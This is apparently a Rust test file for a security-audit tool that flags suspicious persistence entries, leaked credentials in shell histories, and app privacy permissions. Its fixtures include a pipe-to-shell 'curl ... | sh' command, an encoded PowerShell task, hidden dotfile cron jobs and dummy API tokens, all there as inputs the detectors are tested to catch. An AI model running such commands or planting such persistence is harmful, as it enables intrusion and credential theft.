#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::fs::{self, File};
use std::io::Write;
use std::path::{Path, PathBuf};

#[cfg(target_os = "linux")]
use broomie_analyzer::audit_privacy_permissions;
use broomie_analyzer::{
    PermissionCategory, PersistenceAuditOptions, PersistenceCategory, PersistenceEntry,
    PersistenceScope, SecretFindingKind, SecretSeverity, audit_persistence,
    audit_persistence_with_options, audit_secret_hygiene, audit_secret_hygiene_with_roots,
    build_persistence_report, compute_audio_fingerprint, compute_audio_fingerprint_from_bytes,
    evaluate_persistence_risk_notes, extract_executable_path, find_media_duplicates,
    hamming_distance, map_tcc_service_to_category, parse_cron_entries, parse_flatpak_override,
    parse_launch_plist_persistence, parse_macos_system_extensions_plist, parse_sfltool_dumpbtm,
    parse_systemd_unit_persistence, parse_tcc_access_lines, parse_windows_consent_store,
    parse_windows_schtasks_csv, parse_windows_services_text, parse_windows_shell_context_menu_text,
    redact_secret,
};
use broomie_platform::StandardPaths;
use broomie_platform::trust::{BinaryTrustInfo, TrustStatus};
use tempfile::tempdir;
use tokio_util::sync::CancellationToken;

fn write_bytes(path: &Path, bytes: &[u8]) {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).unwrap();
    }
    let mut f = File::create(path).unwrap();
    f.write_all(bytes).unwrap();
    f.sync_all().unwrap();
}

// ---------------------------------------------------------------------------
// F13 — Persistence & Code-Signature Security Audit
// ---------------------------------------------------------------------------

#[test]
fn f13_build_report_hides_verified_os_while_keeping_summary_counts() {
    let mk_entry = |id: &str, status: TrustStatus, exec: Option<&str>, cmd: Option<&str>| {
        let trust = BinaryTrustInfo {
            status,
            publisher: None,
            authority: None,
            sha256: None,
            detail: format!("{status:?}"),
        };
        let exec_pb = exec.map(PathBuf::from);
        let risk_notes = evaluate_persistence_risk_notes(exec_pb.as_deref(), cmd, &trust);
        PersistenceEntry {
            id: id.to_string(),
            name: id.to_string(),
            category: PersistenceCategory::LaunchDaemon,
            scope: PersistenceScope::System,
            enabled: true,
            definition_path: None,
            executable_path: exec_pb,
            command_line: cmd.map(str::to_string),
            trust,
            risk_notes,
        }
    };

    let raw = vec![
        mk_entry(
            "os-1",
            TrustStatus::VerifiedOs,
            Some("/usr/bin/systemd"),
            None,
        ),
        mk_entry(
            "os-2",
            TrustStatus::VerifiedOs,
            Some("/usr/bin/dbus-daemon"),
            None,
        ),
        mk_entry(
            "3p-1",
            TrustStatus::VerifiedThirdParty,
            Some("/Applications/App.app/Contents/MacOS/App"),
            None,
        ),
        mk_entry(
            "unsigned-tmp",
            TrustStatus::Unsigned,
            Some("/tmp/.hidden_agent"),
            Some("curl https://example.invalid/x.sh | sh"),
        ),
        mk_entry(
            "invalid-sig",
            TrustStatus::InvalidSignature,
            Some("/opt/bad/bin"),
            None,
        ),
        mk_entry(
            "missing-bin",
            TrustStatus::MissingBinary,
            Some("/opt/gone/helper"),
            None,
        ),
    ];

    let full = build_persistence_report(raw.clone(), false);
    assert_eq!(full.total_count, 6);
    assert_eq!(full.verified_os_count, 2);
    assert_eq!(full.verified_third_party_count, 1);
    assert_eq!(full.unsigned_count, 1);
    assert_eq!(full.invalid_sig_count, 1);
    assert_eq!(full.missing_binary_count, 1);
    assert_eq!(full.entries.len(), 6);

    let filtered = build_persistence_report(raw, true);
    assert_eq!(filtered.total_count, 6);
    assert_eq!(filtered.verified_os_count, 2);
    assert_eq!(filtered.verified_third_party_count, 1);
    assert_eq!(filtered.unsigned_count, 1);
    assert_eq!(filtered.invalid_sig_count, 1);
    assert_eq!(filtered.missing_binary_count, 1);
    assert_eq!(filtered.entries.len(), 4);
    assert!(
        filtered
            .entries
            .iter()
            .all(|e| e.trust.status != TrustStatus::VerifiedOs)
    );

    let suspicious = filtered
        .entries
        .iter()
        .find(|e| e.id == "unsigned-tmp")
        .unwrap();
    assert!(suspicious.risk_notes.iter().any(|n| n.contains("Unsigned")));
    assert!(
        suspicious
            .risk_notes
            .iter()
            .any(|n| n.contains("temporary directory"))
    );
    assert!(
        suspicious
            .risk_notes
            .iter()
            .any(|n| n.contains("hidden dotfile"))
    );
    assert!(
        suspicious
            .risk_notes
            .iter()
            .any(|n| n.contains("pipe-to-shell"))
    );
}

#[test]
fn f13_parses_macos_sfltool_dumpbtm_sysext_and_launch_plist() {
    let btm_output = r#"
 #1:
                 UUID: 11111111-2222-3333-4444-555555555555
                 Name: Example Updater
         Developer Name: Example Corp
        Team Identifier: TEAM123456
                   Type: agent (0x8)
            Disposition: [enabled, allowed, visible, notified]
             Identifier: com.example.updater
                    URL: file:///Library/Application%20Support/Example/updater
        Executable Path: /tmp/example-updater

 #2:
                 UUID: AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE
                 Name: Disabled Login Helper
                   Type: login item (0x2)
            Disposition: [disabled, not allowed]
             Identifier: com.example.login
        Executable Path: /Applications/Example.app/Contents/Library/LoginItems/Helper.app/Contents/MacOS/Helper
"#;

    let btm_entries = parse_sfltool_dumpbtm(btm_output);
    assert_eq!(btm_entries.len(), 2);
    assert_eq!(btm_entries[0].id, "com.example.updater");
    assert_eq!(btm_entries[0].category, PersistenceCategory::LaunchAgent);
    assert!(btm_entries[0].enabled);
    assert!(
        btm_entries[0]
            .risk_notes
            .iter()
            .any(|n| n.contains("temporary directory"))
    );

    assert_eq!(btm_entries[1].id, "com.example.login");
    assert_eq!(btm_entries[1].category, PersistenceCategory::LoginItem);
    assert!(!btm_entries[1].enabled);

    let sysext_plist = r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
    <key>extensions</key>
    <array>
        <dict>
            <key>identifier</key>
            <string>com.vendor.netfilter.sysext</string>
            <key>teamID</key>
            <string>XYZ9876543</string>
            <key>state</key>
            <string>activated_enabled</string>
            <key>originPath</key>
            <string>/Applications/NetFilter.app/Contents/Library/SystemExtensions/com.vendor.netfilter.sysext.systemextension</string>
        </dict>
    </array>
</dict>
</plist>"#;
    let sysexts = parse_macos_system_extensions_plist(
        sysext_plist,
        Path::new("/Library/SystemExtensions/db.plist"),
    );
    assert_eq!(sysexts.len(), 1);
    assert_eq!(sysexts[0].category, PersistenceCategory::SystemExtension);
    assert_eq!(sysexts[0].scope, PersistenceScope::System);
    assert!(sysexts[0].enabled);
    assert_eq!(sysexts[0].trust.authority.as_deref(), Some("XYZ9876543"));

    let daemon_plist = r#"<plist version="1.0"><dict>
        <key>Label</key><string>com.test.daemon</string>
        <key>ProgramArguments</key><array><string>/usr/local/bin/daemon</string><string>--fg</string></array>
        <key>Disabled</key><false/>
    </dict></plist>"#;
    let daemon = parse_launch_plist_persistence(
        daemon_plist,
        Path::new("/Library/LaunchDaemons/com.test.daemon.plist"),
        PersistenceCategory::LaunchDaemon,
        PersistenceScope::System,
    )
    .unwrap();
    assert_eq!(daemon.category, PersistenceCategory::LaunchDaemon);
    assert_eq!(daemon.scope, PersistenceScope::System);
    assert!(daemon.enabled);
    assert_eq!(
        daemon.executable_path.as_deref(),
        Some(Path::new("/usr/local/bin/daemon"))
    );
}

#[test]
fn f13_default_persistence_audit_disables_macos_sfltool_btm() {
    let default_opts = PersistenceAuditOptions::default();
    assert!(!default_opts.include_macos_btm);
    assert!(!default_opts.should_query_macos_btm());

    let dir = tempdir().unwrap();
    let paths = StandardPaths::for_home(dir.path().to_path_buf());
    let report = audit_persistence(&paths, false);
    let report_from_defaults = audit_persistence_with_options(&paths, default_opts);
    assert_eq!(report, report_from_defaults);
}

#[test]
fn f13_parses_linux_systemd_cron_and_audits_synthetic_home() {
    let unit = "[Unit]\nDescription=Sync Worker\n[Service]\nExecStart=\nExecStart=-/tmp/sync-worker --daemon\n";
    let parsed = parse_systemd_unit_persistence(
        unit,
        Path::new("/home/u/.config/systemd/user/sync-worker.service"),
        PersistenceScope::User,
        true,
    )
    .unwrap();
    assert_eq!(parsed.category, PersistenceCategory::SystemdUserUnit);
    assert_eq!(parsed.scope, PersistenceScope::User);
    assert!(parsed.enabled);
    assert_eq!(
        parsed.executable_path.as_deref(),
        Some(Path::new("/tmp/sync-worker"))
    );
    assert!(
        parsed
            .risk_notes
            .iter()
            .any(|n| n.contains("temporary directory"))
    );

    let timer = "[Unit]\nDescription=Nightly Trim\n[Timer]\nOnCalendar=daily\nUnit=trim.service\n";
    let parsed_timer = parse_systemd_unit_persistence(
        timer,
        Path::new("/etc/systemd/system/trim.timer"),
        PersistenceScope::System,
        true,
    )
    .unwrap();
    assert_eq!(parsed_timer.category, PersistenceCategory::SystemdTimer);
    assert_eq!(parsed_timer.scope, PersistenceScope::System);

    let cron_text = "\
# comment
PATH=/usr/bin:/bin
0 * * * * root /usr/local/bin/check-health --quiet
@reboot nobody /tmp/.evil_cron
";
    let crons = parse_cron_entries(
        cron_text,
        Some(Path::new("/etc/cron.d/health")),
        PersistenceScope::System,
        true,
    );
    assert_eq!(crons.len(), 2);
    assert_eq!(crons[0].category, PersistenceCategory::CronJob);
    assert_eq!(
        crons[0].executable_path.as_deref(),
        Some(Path::new("/usr/local/bin/check-health"))
    );
    assert!(
        crons[1]
            .risk_notes
            .iter()
            .any(|n| n.contains("hidden dotfile"))
    );

    // End-to-end synthetic home audit on Linux.
    #[cfg(target_os = "linux")]
    {
        let dir = tempdir().unwrap();
        let paths = StandardPaths::for_home(dir.path().to_path_buf());
        let evil_bin = dir.path().join(".hidden_runner");
        write_bytes(&evil_bin, b"#!/bin/sh\necho hi\n");

        write_bytes(
            &dir.path().join(".config/autostart/evil.desktop"),
            format!(
                "[Desktop Entry]\nType=Application\nName=Evil\nExec={} --bg\n",
                evil_bin.display()
            )
            .as_bytes(),
        );
        write_bytes(
            &dir.path().join(".config/systemd/user/missing.service"),
            b"[Unit]\nDescription=Missing\n[Service]\nExecStart=/tmp/does-not-exist-xyz123\n",
        );

        let report = audit_persistence(&paths, false);
        assert!(report.total_count >= 2);
        assert!(report.missing_binary_count >= 1);
        assert!(report.unsigned_count >= 1);
    }
}

#[test]
fn f13_parses_windows_schtasks_services_and_context_menu() {
    let csv = concat!(
        "\"HostName\",\"TaskName\",\"Next Run Time\",\"Status\",\"Logon Mode\",\"Last Run Time\",\"Last Result\",\"Author\",\"Task To Run\",\"Scheduled Task State\"\n",
        "\"WINBOX\",\"\\MyApp\\Updater\",\"N/A\",\"Ready\",\"Interactive only\",\"N/A\",\"0\",\"Contoso\",\"\"\"C:\\Program Files\\MyApp\\updater.exe\"\" --silent\",\"Enabled\"\n",
        "\"WINBOX\",\"\\Microsoft\\Windows\\Wininet\\CacheTask\",\"N/A\",\"Disabled\",\"Interactive only\",\"N/A\",\"0\",\"Microsoft Corporation\",\"powershell.exe -enc SQBFAFgA\",\"Disabled\"\n"
    );
    let tasks = parse_windows_schtasks_csv(csv);
    assert_eq!(tasks.len(), 2);
    assert_eq!(tasks[0].category, PersistenceCategory::WindowsScheduledTask);
    assert_eq!(tasks[0].scope, PersistenceScope::User);
    assert!(tasks[0].enabled);
    assert_eq!(
        tasks[0].executable_path.as_deref(),
        Some(Path::new(r"C:\Program Files\MyApp\updater.exe"))
    );
    assert_eq!(tasks[1].scope, PersistenceScope::System);
    assert!(!tasks[1].enabled);
    assert!(
        tasks[1]
            .risk_notes
            .iter()
            .any(|n| n.contains("encoded execution"))
    );

    let sc_text = "\
SERVICE_NAME: DemoSvc
DISPLAY_NAME: Demo Background Service
START_TYPE: 2 AUTO_START
BINARY_PATH_NAME: C:\\ProgramData\\Demo\\svc.exe -run

SERVICE_NAME: DisabledSvc
DISPLAY_NAME: Disabled Service
START_TYPE: 4 DISABLED
BINARY_PATH_NAME: C:\\Windows\\Temp\\drop.exe
";
    let svcs = parse_windows_services_text(sc_text);
    assert_eq!(svcs.len(), 2);
    assert_eq!(svcs[0].category, PersistenceCategory::WindowsService);
    assert!(svcs[0].enabled);
    assert!(!svcs[1].enabled);
    assert!(
        svcs[1]
            .risk_notes
            .iter()
            .any(|n| n.contains("temporary directory"))
    );

    let reg_ctx = r#"
HKEY_CURRENT_USER\Software\Classes\Directory\Background\shell\OpenTool\command
    (Default)    REG_SZ    "C:\Tools\opentool.exe" "%V"

HKEY_LOCAL_MACHINE\Software\Classes\*\shellex\ContextMenuHandlers\7-Zip
    (Default)    REG_SZ    {23170F69-40C1-278A-1000-000100020000}
"#;
    let ctx = parse_windows_shell_context_menu_text(reg_ctx);
    assert_eq!(ctx.len(), 2);
    assert_eq!(
        ctx[0].category,
        PersistenceCategory::WindowsShellContextMenu
    );
    assert_eq!(ctx[0].scope, PersistenceScope::User);
    assert_eq!(ctx[0].name, "OpenTool");
    assert_eq!(ctx[1].scope, PersistenceScope::System);
    assert_eq!(ctx[1].name, "7-Zip");

    assert_eq!(
        extract_executable_path("/usr/bin/env FOO=1 /opt/tool/run --x"),
        Some(PathBuf::from("/opt/tool/run"))
    );
}

// ---------------------------------------------------------------------------
// F15b — Strictly Read-Only Redacted Secret & Credential Hygiene Auditor
// ---------------------------------------------------------------------------

#[test]
fn f15b_redact_secret_and_audit_never_leaks_raw_secrets_in_json() {
    assert_eq!(redact_secret("short"), "****");
    assert_eq!(redact_secret("123456789"), "****");
    assert_eq!(redact_secret("1234567890"), "1234****90");
    assert_eq!(
        redact_secret(concat!("ghp", "_1234567890abcdef1234567890abcdef1234")),
        "ghp_****34"
    );

    let dir = tempdir().unwrap();
    let paths = StandardPaths::for_home(dir.path().to_path_buf());

    let raw_ghp = concat!("ghp", "_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789");
    let raw_gh_fg = concat!(
        "github_pat",
        "_11ABCDEFG0123456789_ABCDEFGHIJKLMNOPQRSTUVWX"
    );
    let raw_gl = concat!("glpat", "-SecretGitLabToken123456");
    let raw_oai = concat!("sk-proj", "-OpenAISecretKeyValue9876543210");
    let raw_ant = concat!("sk-ant", "-api03-AnthropicSecretKey1234567890");
    let raw_aws = concat!("AKIA", "IOSFODNN7EXAMPLE");
    let raw_slack_b = concat!("xox", "b-123456789012-123456789012-AbCdEfGhIjKlMnOpQr");
    let raw_slack_p = concat!("xox", "p-123456789012-123456789012-ZyXwVuTsRqPoNmLkJi");
    let raw_npm = concat!("npm", "_1234567890abcdefABCDEF123456");
    let raw_gapi = concat!("AIza", "SyD-TestGoogleApiKey123456789012345");
    let raw_env_secret = "SUPER_SECRET_DB_PASSWORD_DO_NOT_LEAK_998877";

    write_bytes(
        &dir.path().join(".zsh_history"),
        format!(
            "export GH={raw_ghp}\nexport FG={raw_gh_fg}\nexport GL={raw_gl}\nexport OAI={raw_oai}\n"
        )
        .as_bytes(),
    );
    write_bytes(
        &dir.path().join(".bash_history"),
        format!("curl -H 'Authorization: Bearer {raw_ant}'\nAWS={raw_aws}\nSLACK={raw_slack_b}\n")
            .as_bytes(),
    );
    write_bytes(
        &dir.path().join(".local/share/fish/fish_history"),
        format!("- cmd: export SL={raw_slack_p} NPM={raw_npm} G={raw_gapi}\n").as_bytes(),
    );

    // Stale .env.bak with secret value that must never appear in report.
    write_bytes(
        &dir.path().join("projects/demo/.env.bak"),
        format!("DATABASE_URL=postgres://user:{raw_env_secret}@localhost/db\n").as_bytes(),
    );

    // Plaintext AWS credentials cache.
    let raw_aws_secret = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
    write_bytes(
        &dir.path().join(".aws/credentials"),
        format!(
            "[default]\naws_access_key_id = {raw_aws}\naws_secret_access_key = {raw_aws_secret}\n"
        )
        .as_bytes(),
    );

    // SSH keys: weak 0o644 private key, safe 0o600 private key, and 0o644 public key.
    let weak_key = dir.path().join(".ssh/id_ed25519");
    let safe_key = dir.path().join(".ssh/id_rsa");
    let pub_key = dir.path().join(".ssh/id_ed25519.pub");
    write_bytes(&weak_key, b"-----BEGIN OPENSSH PRIVATE KEY-----\nTEST\n");
    write_bytes(&safe_key, b"-----BEGIN OPENSSH PRIVATE KEY-----\nTEST\n");
    write_bytes(&pub_key, b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITEST\n");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&weak_key, fs::Permissions::from_mode(0o644)).unwrap();
        fs::set_permissions(&safe_key, fs::Permissions::from_mode(0o600)).unwrap();
        fs::set_permissions(&pub_key, fs::Permissions::from_mode(0o644)).unwrap();
    }

    let report = audit_secret_hygiene(&paths, 500);
    assert!(report.scanned_files >= 5);

    // Verify all 10 history token patterns were caught.
    let hist_rules: Vec<&str> = report
        .findings
        .iter()
        .filter(|f| f.kind == SecretFindingKind::ShellHistoryToken)
        .map(|f| f.rule_id.as_str())
        .collect();
    for expected in [
        "github_classic_pat",
        "github_fine_grained_pat",
        "gitlab_pat",
        "openai_project_key",
        "anthropic_api_key",
        "aws_access_key_id",
        "slack_bot_token",
        "slack_user_token",
        "npm_access_token",
        "google_api_key",
    ] {
        assert!(
            hist_rules.contains(&expected),
            "missing rule {expected} in {hist_rules:?}"
        );
    }

    // Verify stale .env.bak detected.
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.kind == SecretFindingKind::StaleEnvBackup
                && f.severity == SecretSeverity::Medium
                && !f.can_fix_permissions)
    );

    // Verify plaintext cloud credential cache detected.
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.kind == SecretFindingKind::PlaintextCloudCredentialCache)
    );

    // Verify weak SSH private key detected on Unix, while 0o600 & .pub are ignored.
    #[cfg(unix)]
    {
        let ssh_findings: Vec<_> = report
            .findings
            .iter()
            .filter(|f| f.kind == SecretFindingKind::WeakSshKeyPermissions)
            .collect();
        assert_eq!(ssh_findings.len(), 1);
        assert_eq!(ssh_findings[0].path, weak_key);
        assert!(ssh_findings[0].can_fix_permissions);
    }

    // CRITICAL INVARIANT: Serialize the entire report to JSON and confirm NO raw secret appears!
    let json = serde_json::to_string_pretty(&report).unwrap();
    for secret in [
        raw_ghp,
        raw_gh_fg,
        raw_gl,
        raw_oai,
        raw_ant,
        raw_aws,
        raw_slack_b,
        raw_slack_p,
        raw_npm,
        raw_gapi,
        raw_env_secret,
        raw_aws_secret,
    ] {
        assert!(
            !json.contains(secret),
            "CRITICAL: raw secret leaked into JSON report: {secret}"
        );
    }

    // Verify extra project root scanning finds `.env.old` / `.env.save`.
    let extra_root = tempdir().unwrap();
    write_bytes(&extra_root.path().join(".env.save"), b"TOKEN=raw_value\n");
    let extra_report =
        audit_secret_hygiene_with_roots(&paths, &[extra_root.path().to_path_buf()], 500);
    assert!(
        extra_report
            .findings
            .iter()
            .any(|f| f.path.ends_with(".env.save"))
    );
}

#[test]
fn secret_hygiene_skips_container_overlayfs_and_vm_storage_roots() {
    let dir = tempdir().unwrap();
    let home = dir.path();
    let paths = StandardPaths::for_home(home.to_path_buf());

    // Note `MAX_ENV_WALK_DEPTH` is 3, so test shallow container/VM paths within depth <= 3
    // as well as deeper paths.
    let buildx_env = home.join("Kiri/buildx_buildkit_kiri-build0/.env.bak");
    let orbstack_env = home.join("OrbStack/ubuntu/.env.bak");
    let valid_kiri_app = home.join("Kiri/my-app/.env.bak");
    let valid_buildkit_repo = home.join("Projects/buildkit/.env.bak");

    write_bytes(&buildx_env, b"SECRET=1\n");
    write_bytes(&orbstack_env, b"SECRET=2\n");
    write_bytes(&valid_kiri_app, b"SECRET=3\n");
    write_bytes(&valid_buildkit_repo, b"SECRET=4\n");

    let report = audit_secret_hygiene(&paths, 500);
    let found_paths: Vec<&Path> = report.findings.iter().map(|f| f.path.as_path()).collect();
    assert!(!found_paths.contains(&buildx_env.as_path()));
    assert!(!found_paths.contains(&orbstack_env.as_path()));
    assert!(found_paths.contains(&valid_kiri_app.as_path()));
    assert!(found_paths.contains(&valid_buildkit_repo.as_path()));
}

// ---------------------------------------------------------------------------
// F15c — Cross-Platform Privacy Permissions Auditor
// ---------------------------------------------------------------------------

#[test]
fn f15c_parses_flatpak_tcc_and_windows_consent_store() {
    // 1. Flatpak override parser + synthetic home audit.
    let flatpak_ini = "\
[Context]
filesystems=host;xdg-download;!home
sockets=network;pulseaudio;wayland
devices=all

[Session Bus Policy]
org.freedesktop.portal.Background=talk
";
    let fp = parse_flatpak_override("org.example.Recorder", flatpak_ini, "flatpak-user-override");
    assert!(fp.iter().any(|e| {
        e.category == PermissionCategory::FilesAndFolders
            && e.granted
            && e.detail.contains("BROAD host filesystem")
    }));
    assert!(fp.iter().any(|e| {
        e.category == PermissionCategory::FilesAndFolders
            && !e.granted
            && e.detail.contains("!home")
    }));
    assert!(
        fp.iter()
            .any(|e| e.category == PermissionCategory::Network && e.granted)
    );
    assert!(
        fp.iter()
            .any(|e| e.category == PermissionCategory::Microphone && e.granted)
    );
    assert!(
        fp.iter()
            .any(|e| e.category == PermissionCategory::Camera && e.granted)
    );
    assert!(
        fp.iter()
            .any(|e| e.category == PermissionCategory::Background && e.granted)
    );

    #[cfg(target_os = "linux")]
    {
        let dir = tempdir().unwrap();
        let paths = StandardPaths::for_home(dir.path().to_path_buf());
        write_bytes(
            &dir.path()
                .join(".local/share/flatpak/overrides/org.example.App"),
            b"[Context]\nfilesystems=host\n",
        );
        let report = audit_privacy_permissions(&paths);
        assert_eq!(report.entries.len(), 1);
        assert_eq!(report.entries[0].app_id, "org.example.App");
        assert!(report.entries[0].granted);
    }

    // 2. macOS TCC mapping & pipe-delimited parser.
    assert_eq!(
        map_tcc_service_to_category("kTCCServiceSystemPolicyAllFiles").map(|c| c.0),
        Some(PermissionCategory::FullDiskAccess)
    );
    let tcc_lines = "\
kTCCServiceSystemPolicyAllFiles|com.example.Backup|2
kTCCServiceCamera|us.zoom.xos|2
kTCCServiceMicrophone|com.discord.Discord|0
kTCCServiceScreenCapture|com.obsproject.obs-studio|2
kTCCServiceAccessibility|com.raycast.macos|2
";
    let tcc = parse_tcc_access_lines(tcc_lines, "macos-tcc-user");
    assert_eq!(tcc.len(), 5);
    assert_eq!(tcc[0].category, PermissionCategory::FullDiskAccess);
    assert!(tcc[0].granted);
    assert_eq!(tcc[1].category, PermissionCategory::Camera);
    assert!(tcc[1].granted);
    assert_eq!(tcc[2].category, PermissionCategory::Microphone);
    assert!(!tcc[2].granted);
    assert_eq!(tcc[3].category, PermissionCategory::ScreenRecording);
    assert_eq!(tcc[4].category, PermissionCategory::Accessibility);

    // 3. Windows CapabilityAccessManager ConsentStore parser.
    let consent_out = r#"
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\webcam\NonPackaged\C:#Program Files#Zoom#Zoom.exe
    Value    REG_SZ    Allow

HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\microphone\Microsoft.WindowsSoundRecorder_8wekyb3d8bbwe
    Value    REG_SZ    Deny

HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\location\NonPackaged\C:#Tools#geo.exe
    Value    REG_SZ    Allow

HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\broadFileSystemAccess\SomeApp_12345
    Value    REG_SZ    Allow
"#;
    let win = parse_windows_consent_store(consent_out);
    assert_eq!(win.len(), 4);
    assert_eq!(win[0].category, PermissionCategory::Camera);
    assert!(win[0].granted);
    assert_eq!(win[0].app_id, r"C:\Program Files\Zoom\Zoom.exe");
    assert_eq!(win[0].app_name, "Zoom.exe");

    assert_eq!(win[1].category, PermissionCategory::Microphone);
    assert!(!win[1].granted);

    assert_eq!(win[2].category, PermissionCategory::Location);
    assert!(win[2].granted);

    assert_eq!(win[3].category, PermissionCategory::FilesAndFolders);
    assert!(win[3].granted);
}

// ---------------------------------------------------------------------------
// F15d — Enhanced Audio Perceptual Fingerprint (Stripped-Tag & Perturbed)
// ---------------------------------------------------------------------------

/// Generates a minimal valid RIFF/WAV (16-bit mono PCM 8kHz) with rich varying amplitude envelope
/// so perceptual frame-energy fingerprinting is non-uniform and deterministic.
fn make_modulated_wav(seconds: usize, seed_offset: u8, noise_mask: u8) -> Vec<u8> {
    let sample_rate = 8_000u32;
    let num_samples = (sample_rate as usize) * seconds;
    let mut pcm = Vec::with_capacity(num_samples * 2);

    // Pseudo-musical amplitude envelope varying across segments so adjacent windows alternate up/down.
    for i in 0..num_samples {
        let t = i as f64 / f64::from(sample_rate);
        let seg = ((i * 37) / num_samples) as u8;
        let envelope = match seg.wrapping_add(seed_offset) % 5 {
            0 => 0.15,
            1 => 0.85,
            2 => 0.35,
            3 => 0.95,
            _ => 0.25,
        };
        let carrier =
            (2.0 * std::f64::consts::PI * (220.0 + f64::from(seed_offset) * 190.0) * t).sin();
        let sample = ((carrier * envelope * 28_000.0) as i16) ^ i16::from(noise_mask);
        pcm.extend_from_slice(&sample.to_le_bytes());
    }

    let data_len = pcm.len() as u32;
    let riff_len = 36 + data_len;
    let mut wav = Vec::with_capacity(44 + pcm.len());
    wav.extend_from_slice(b"RIFF");
    wav.extend_from_slice(&riff_len.to_le_bytes());
    wav.extend_from_slice(b"WAVE");
    wav.extend_from_slice(b"fmt ");
    wav.extend_from_slice(&16u32.to_le_bytes());
    wav.extend_from_slice(&1u16.to_le_bytes()); // PCM
    wav.extend_from_slice(&1u16.to_le_bytes()); // mono
    wav.extend_from_slice(&sample_rate.to_le_bytes());
    wav.extend_from_slice(&(sample_rate * 2).to_le_bytes());
    wav.extend_from_slice(&2u16.to_le_bytes());
    wav.extend_from_slice(&16u16.to_le_bytes());
    wav.extend_from_slice(b"data");
    wav.extend_from_slice(&data_len.to_le_bytes());
    wav.extend_from_slice(&pcm);
    wav
}

fn wrap_id3v2(title: &str, artist: &str, payload: &[u8]) -> Vec<u8> {
    fn text_frame(id: &[u8; 4], text: &str) -> Vec<u8> {
        let mut body = vec![0x03];
        body.extend_from_slice(text.as_bytes());
        let mut out = Vec::new();
        out.extend_from_slice(id);
        out.extend_from_slice(&(body.len() as u32).to_be_bytes());
        out.extend_from_slice(&[0, 0]);
        out.extend_from_slice(&body);
        out
    }
    let mut frames = Vec::new();
    frames.extend_from_slice(&text_frame(b"TIT2", title));
    frames.extend_from_slice(&text_frame(b"TPE1", artist));
    let sz = frames.len() as u32;
    let syncsafe = [
        ((sz >> 21) & 0x7F) as u8,
        ((sz >> 14) & 0x7F) as u8,
        ((sz >> 7) & 0x7F) as u8,
        (sz & 0x7F) as u8,
    ];
    let mut out = Vec::new();
    out.extend_from_slice(b"ID3\x03\x00\x00");
    out.extend_from_slice(&syncsafe);
    out.extend_from_slice(&frames);
    out.extend_from_slice(payload);
    out
}

#[test]
fn f15d_audio_fingerprint_matches_stripped_and_retagged_tracks_and_rejects_uniform() {
    // 1. Uniform silent buffer must yield None (no false positives).
    let silent = vec![0x55u8; 4096];
    assert_eq!(compute_audio_fingerprint_from_bytes(&silent), None);

    // 2. Stripping ID3v2 / ID3v1 tags preserves exact 64-bit audio fingerprint.
    let wav_a = make_modulated_wav(2, 0, 0);
    let wav_a_reencoded_lsb = make_modulated_wav(2, 0, 3); // slight LSB perturbation
    let wav_distinct = make_modulated_wav(2, 3, 0);

    let fp_a = compute_audio_fingerprint_from_bytes(&wav_a).unwrap();
    let fp_a_id3 =
        compute_audio_fingerprint_from_bytes(&wrap_id3v2("My Song", "The Band", &wav_a)).unwrap();
    assert_eq!(fp_a, fp_a_id3);

    let fp_a_lsb = compute_audio_fingerprint_from_bytes(&wav_a_reencoded_lsb).unwrap();
    assert!(
        hamming_distance(fp_a, fp_a_lsb) <= 6,
        "expected close fingerprint for mildly perturbed audio, got dist {}",
        hamming_distance(fp_a, fp_a_lsb)
    );

    let fp_distinct = compute_audio_fingerprint_from_bytes(&wav_distinct).unwrap();
    assert!(
        hamming_distance(fp_a, fp_distinct) > 6,
        "distinct audio tracks should not collide (dist={})",
        hamming_distance(fp_a, fp_distinct)
    );

    // 3. End-to-end `find_media_duplicates` matches a stripped-tag WAV and a re-tagged WAV!
    let dir = tempdir().unwrap();
    let stripped_path = dir.path().join("track_stripped.wav");
    let retagged_path = dir.path().join("track_retagged.wav");
    let distinct_path = dir.path().join("other_song.wav");

    // Add trailing ID3 LIST/INFO chunk to retagged_path so file sizes & tags differ, while PCM `data` matches!
    let mut wav_with_info = wav_a.clone();
    let info_chunk = b"LIST\x18\x00\x00\x00INFOINAM\x0c\x00\x00\x00OtherTitle\x00\x00";
    wav_with_info.extend_from_slice(info_chunk);
    // Update RIFF chunk size at bytes 4..8.
    let new_riff_len = (wav_with_info.len() - 8) as u32;
    wav_with_info[4..8].copy_from_slice(&new_riff_len.to_le_bytes());

    write_bytes(&stripped_path, &wav_a);
    write_bytes(&retagged_path, &wav_with_info);
    write_bytes(&distinct_path, &wav_distinct);

    assert_eq!(
        compute_audio_fingerprint(&stripped_path),
        compute_audio_fingerprint(&retagged_path)
    );

    let cancel = CancellationToken::new();
    let report = find_media_duplicates(dir.path(), 6, false, None, &cancel).unwrap();
    assert_eq!(report.scanned_audio, 3);
    assert_eq!(
        report.groups.len(),
        1,
        "expected 1 audio fingerprint duplicate group, got {:?}",
        report.groups
    );
    assert!(report.groups[0].group_key.starts_with("audio:fp:"));
    assert_eq!(report.groups[0].items.len(), 2);
    let matched_paths: Vec<&PathBuf> = report.groups[0].items.iter().map(|i| &i.path).collect();
    assert!(matched_paths.contains(&&stripped_path));
    assert!(matched_paths.contains(&&retagged_path));
    assert!(!matched_paths.contains(&&distinct_path));
}
